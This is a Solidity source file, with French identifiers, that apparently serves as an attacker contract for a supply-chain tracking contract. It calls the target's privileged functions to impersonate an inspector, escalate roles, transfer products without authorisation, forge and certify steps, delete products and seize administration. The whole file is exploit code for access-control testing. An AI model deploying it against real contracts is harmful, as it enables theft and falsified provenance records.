
// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface ISupplyChainTrust {
    enum Role {
        Aucun,
        Fournisseur,
        Fabricant,
        Distributeur,
        Detaillant,
        OrganismeControle
    }

    function enregistrerActeur(
        address compte,
        string calldata nom,
        Role role
    ) external;

    function modifierRole(address compte, Role nouveauRole) external;

    function creerProduit(
        string calldata referenceProduit,
        string calldata description
    ) external returns (uint);

    function transfererProduit(
        uint idProduit,
        address nouveauProprietaire,
        string calldata etapeNom,
        string calldata localisation
    ) external;

    function ajouterEtape(
        uint idProduit,
        string calldata nomEtape,
        string calldata localisation,
        string calldata commentaire
    ) external;

    function verifierEtape(uint idProduit, uint indexEtape) external;

    function retirerProduit(uint idProduit) external;

    function changerAdministrateur(address nouveauAdmin) external;
}

contract SupplyChainTrust_Attaquant {
    ISupplyChainTrust public cible;

    constructor(address adresseCible) {
        cible = ISupplyChainTrust(adresseCible);
    }

    function usurperRole(address compte) external {
        cible.enregistrerActeur(
            compte,
            "Faux controleur",
            ISupplyChainTrust.Role.OrganismeControle
        );
    }

    function modifierRoleVictime(address compte) external {
        cible.modifierRole(
            compte,
            ISupplyChainTrust.Role.OrganismeControle
        );
    }

    function creerProduitFake(
        string calldata ref,
        string calldata desc
    ) external returns (uint) {
        return cible.creerProduit(ref, desc);
    }

    function volerProduit(uint id, address destinataire) external {
        cible.transfererProduit(
            id,
            destinataire,
            "Transfert non autorise",
            "Lieu inconnu"
        );
    }

    function ajouterFausseEtape(uint id) external {
        cible.ajouterEtape(
            id,
            "Etape falsifiee",
            "Lieu fictif",
            "Information inventee"
        );
    }

    function certifierSansControle(uint id, uint index) external {
        cible.verifierEtape(id, index);
    }

    function supprimerProduit(uint id) external {
        cible.retirerProduit(id);
    }

    function prendreAdministration(address nouveauAdmin) external {
        cible.changerAdministrateur(nouveauAdmin);
    }
}

